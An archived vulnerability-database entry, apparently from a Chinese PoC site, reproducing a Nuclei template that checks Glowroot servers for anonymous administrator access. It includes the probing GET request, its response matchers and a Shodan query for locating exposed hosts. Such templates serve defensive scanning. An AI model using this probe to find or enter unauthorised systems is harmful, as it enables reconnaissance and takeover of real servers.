---
title: 'unauthenticated-glowroot: Glowroot Anonymous User'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Glowroot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthenticated-glowroot.yaml
biupoc_url: https://poc.biu.life/ti/jjWvIzZKEaGg8k-jpCIFFyVU0QeLy18sytHvs-Sbe4YZwG1YjNpwpcZ0K4dZ2QZfc4hZ2YjwKpsO0QOUQzCrPgFFXQ
references:
- https://github.com/glowroot/glowroot/issues/1074
- https://github.com/glowroot/glowroot/issues/613
- https://github.com/glowroot/glowroot/issues/745
- https://fadymoheb.com/posts/Zero_Glow/
- https://www.scribd.com/document/750003702/nykaa
---

# unauthenticated-glowroot: Glowroot Anonymous User

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jjWvIzZKEaGg8k-jpCIFFyVU0QeLy18sytHvs-Sbe4YZwG1YjNpwpcZ0K4dZ2QZfc4hZ2YjwKpsO0QOUQzCrPgFFXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Glowroot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Anonymous user access allows to understand the host internals

## PoC

```yaml
id: unauthenticated-glowroot

info:
  name: Glowroot Anonymous User
  author: pussycat0x
  severity: high
  description: Anonymous user access allows to understand the host internals
  metadata:
    max-request: 1
    shodan-query: http.title:"Glowroot"
  tags: misconfig,unauth,glowroot,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/backend/admin/users?username=anonymous'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username":"anonymous"'
          - '"Administrator"'
          - '"newPassword":""'
        condition: and

      - type: word
        words:
          - "application/json"
        part: header

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b302f21e2fc3a94edb49d5f64563e8cc1409185b0de8f333809376fb006e697c022100b45d7d39c05ec2fbcef0daa2bb4cd9e2b01f6d4cd9930b973147231ef5f603a9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauthenticated-glowroot-glowroot-anonymous-user.yaml`](../../pocs/2025/2025_unauthenticated-glowroot-glowroot-anonymous-user.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthenticated-glowroot.yaml
- https://github.com/glowroot/glowroot/issues/1074
- https://github.com/glowroot/glowroot/issues/613
- https://github.com/glowroot/glowroot/issues/745
- https://fadymoheb.com/posts/Zero_Glow/
- https://www.scribd.com/document/750003702/nykaa
